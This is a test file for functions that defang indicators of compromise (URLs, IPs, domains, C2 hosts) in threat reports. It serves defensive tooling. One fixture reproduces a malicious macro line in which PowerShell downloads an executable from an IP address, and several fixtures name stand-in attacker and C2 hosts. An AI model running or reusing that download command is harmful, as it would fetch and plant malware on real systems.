import { describe, expect, test } from "vitest";
import type { Indicator } from "../../../shared/report.ts";
import { defang, defangText } from "./defang.ts";

const values: [Indicator["kind"], string, string][] = [
  ["url", "http://evil.com/a.php", "hxxp://evil[.]com/a.php"],
  ["url", "https://evil.com:8443/a/b.exe?x=1#y", "hxxps://evil[.]com:8443/a/b.exe?x=1#y"],
  ["url", "HTTPS://EVIL.COM/", "HXXPS://EVIL[.]COM/"],
  ["url", "ftp://files.evil.com/x", "fxp://files[.]evil[.]com/x"],
  ["url", "tcp://evil.com:4444", "tcp://evil[.]com:4444"],
  ["url", "http://google.com@evil.com/login", "hxxp://google[.]com[@]evil[.]com/login"],
  ["url", "http://user:pass@evil.com/", "hxxp://user:pass[@]evil[.]com/"],
  ["url", "http://45.9.148.3:80/x.exe", "hxxp://45[.]9[.]148[.]3:80/x.exe"],
  ["url", "http://3232235777/", "hxxp://3232235777/"],
  ["url", "http://[2001:db8::1]:8080/x", "hxxp://[2001[:]db8[:][:]1]:8080/x"],
  ["url", "http://[::]/", "hxxp://[[:][:]]/"],
  ["url", "http://пример.рф/файл", "hxxp://пример[.]рф/файл"],
  ["url", "http://xn--e1afmkfd.xn--p1ai/", "hxxp://xn--e1afmkfd[.]xn--p1ai/"],
  ["url", "http://evil。com/", "hxxp://evil[。]com/"],
  ["url", "http://evil.com/?next=http://other.com/", "hxxp://evil[.]com/?next=hxxp://other[.]com/"],
  ["url", "http://evil.com/files/other.com/x.zip", "hxxp://evil[.]com/files/other.com/x.zip"],
  ["url", "evil.banana/setup.exe", "evil[.]banana/setup.exe"],
  ["url", "//evil.banana/x.js", "//evil[.]banana/x.js"],
  ["url", "mailto:a@evil.com", "mailto:a[@]evil[.]com"],
  ["domain", "c2.evil.banana", "c2[.]evil[.]banana"],
  ["domain", "localhost", "localhost"],
  ["ipv4", "45.9.148.3", "45[.]9[.]148[.]3"],
  ["ipv6", "2001:db8::1", "2001[:]db8[:][:]1"],
  ["ipv6", "::ffff:45.9.148.3", "[:][:]ffff[:]45[.]9[.]148[.]3"],
  ["email", "first.last@mail.evil.com", "first.last[@]mail[.]evil[.]com"],
  ["file-path", String.raw`C:\Users\a.b\evil.com`, String.raw`C:\Users\a.b\evil.com`],
  ["file-path", "/usr/share/evil.com", "/usr/share/evil.com"],
  ["file-path", String.raw`\\evil.com\s\x.exe`, String.raw`\\evil[.]com\s\x.exe`],
  ["file-path", String.raw`\\evil.com@80\s\x.exe`, String.raw`\\evil[.]com[@]80\s\x.exe`],
  ["file-path", String.raw`\\.\pipe\a.b`, String.raw`\\.\pipe\a.b`],
  ["registry-key", String.raw`HKCU\Software\evil.com`, String.raw`HKCU\Software\evil.com`],
  ["registry-key", "HKCU\\x\\http://evil.com", "HKCU\\x\\hxxp://evil[.]com"],
  [
    "wallet",
    "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq",
    "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq",
  ],
];

const texts: [string, string, string][] = [
  ["a full stop after a link", "See http://evil.com.", "See hxxp://evil[.]com."],
  ["an ellipsis after a link", "http://evil.com...", "hxxp://evil[.]com..."],
  ["a link in brackets", "(http://evil.com/a), next", "(hxxp://evil[.]com/a), next"],
  [
    "macro source",
    'Shell "powershell iwr http://45.9.148.3/a.exe -o a.exe"\nCall Load("evil.com", 80)',
    'Shell "powershell iwr hxxp://45[.]9[.]148[.]3/a.exe -o a.exe"\nCall Load("evil[.]com", 80)',
  ],
  ["a link built from pieces", '"http://" & "evil.com"', '"hxxp://" & "evil[.]com"'],
  [
    "escaped slashes",
    String.raw`"http:\/\/evil.com\/a.js"`,
    String.raw`"hxxp:\/\/evil[.]com\/a.js"`,
  ],
  ["backslashes", String.raw`http:\\evil.com\a.js`, String.raw`hxxp:\\evil[.]com\a.js`],
  ["two links in one word", "http://a.com|http://b.com", "hxxp://a[.]com|hxxp://b[.]com"],
  ["a network path", String.raw`copy \\evil.com\s\x.exe`, String.raw`copy \\evil[.]com\s\x.exe`],
  ["a link without a scheme", 'src="//evil.banana/x.js"', 'src="//evil[.]banana/x.js"'],
  [
    "an address list",
    "10.0.0.1-10.0.0.5,8.8.8.8:53",
    "10[.]0[.]0[.]1-10[.]0[.]0[.]5,8[.]8[.]8[.]8:53",
  ],
  ["an address in a path", "http://evil.com/1.2.3.4/a", "hxxp://evil[.]com/1[.]2[.]3[.]4/a"],
  ["an IPv6 address", "connect 2001:db8::1 now", "connect 2001[:]db8[:][:]1 now"],
  ["an address after numbers", "10:80:1.2.3.4", "10:80:1[.]2[.]3[.]4"],
  ["mail", "Write to a.b@evil.com!", "Write to a.b[@]evil[.]com!"],
  ["an address inside Chinese text", "连接1.2.3.4。然后", "连接1[.]2[.]3[.]4。然后"],
  ["mail at an address", "root@45.9.148.3", "root@45[.]9[.]148[.]3"],
  ["a bare host", "c2: blade-govern.sbs", "c2: blade-govern[.]sbs"],
  ["an uppercase host", "ping EVIL.COM", "ping EVIL[.]COM"],
  ["an unknown ending after www", "www.evil.banana", "www[.]evil[.]banana"],
  ["an ending that is also a file type, with a path", "evil.sh/x", "evil[.]sh/x"],
  [
    "half of it defanged already",
    "www.evil[.]com and hxxp://evil.com",
    "www[.]evil[.]com and hxxp://evil[.]com",
  ],
  ["an encoded link", "u=http%3A%2F%2Fevil.com", "u=http%3A%2F%2Fevil[.]com"],
];

const untouched = [
  "report.final.exe",
  "invoice.pdf setup.zip run.sh kernel32.dll jquery.min.js archive.tar.gz",
  String.raw`C:\Users\me\evil.com`,
  String.raw`"C:\\Users\\me\\evil.com"`,
  String.raw`HKLM\Software\evil.com\Run`,
  'CreateObject("WScript.Shell").Run',
  "Imports System.Net",
  "ADODB.Stream",
  "button.click()",
  "std::string a::b dead::beef",
  "12:30:45 00:11:22:33:44:55",
  "aa:bb:cc:dd:ee:ff:00:11:22:33:44:55:66:77:88:99:aa:bb:cc:dd",
  "1.3.6.1.5.5.7.3.3",
  "v1.2.3.4 1.2.3 999.1.1.1",
  "pkg@1.2.3",
  "",
];

describe("defang", () => {
  test.each(values)("%s %s", (kind, value, defanged) => {
    expect(defang(value, kind)).toBe(defanged);
  });

  test.each(values)("%s %s stays the same the second time", (kind, value, defanged) => {
    expect(defang(defang(value, kind), kind)).toBe(defanged);
  });
});

describe("defangText", () => {
  test.each(texts)("breaks %s", (_name, text, defanged) => {
    expect(defangText(text)).toBe(defanged);
  });

  test.each([...texts.map(([, text]) => text), ...values.map(([, value]) => value)])(
    "%j stays the same the second time",
    (text) => {
      expect(defangText(defangText(text))).toBe(defangText(text));
    },
  );

  test.each(untouched)("leaves %j alone", (text) => {
    expect(defangText(text)).toBe(text);
  });

  test.each([
    "a",
    "a.",
    ".",
    ":",
    "a@",
    "://",
    "[",
    "[:",
    "1.",
    "\\\\",
    "http://[",
    "a:",
    "http://a.",
  ])("handles a long run of %j without freezing", (piece) => {
    const started = performance.now();
    defangText(piece.repeat(200_000 / piece.length));
    expect(performance.now() - started).toBeLessThan(2_000);
  });
});
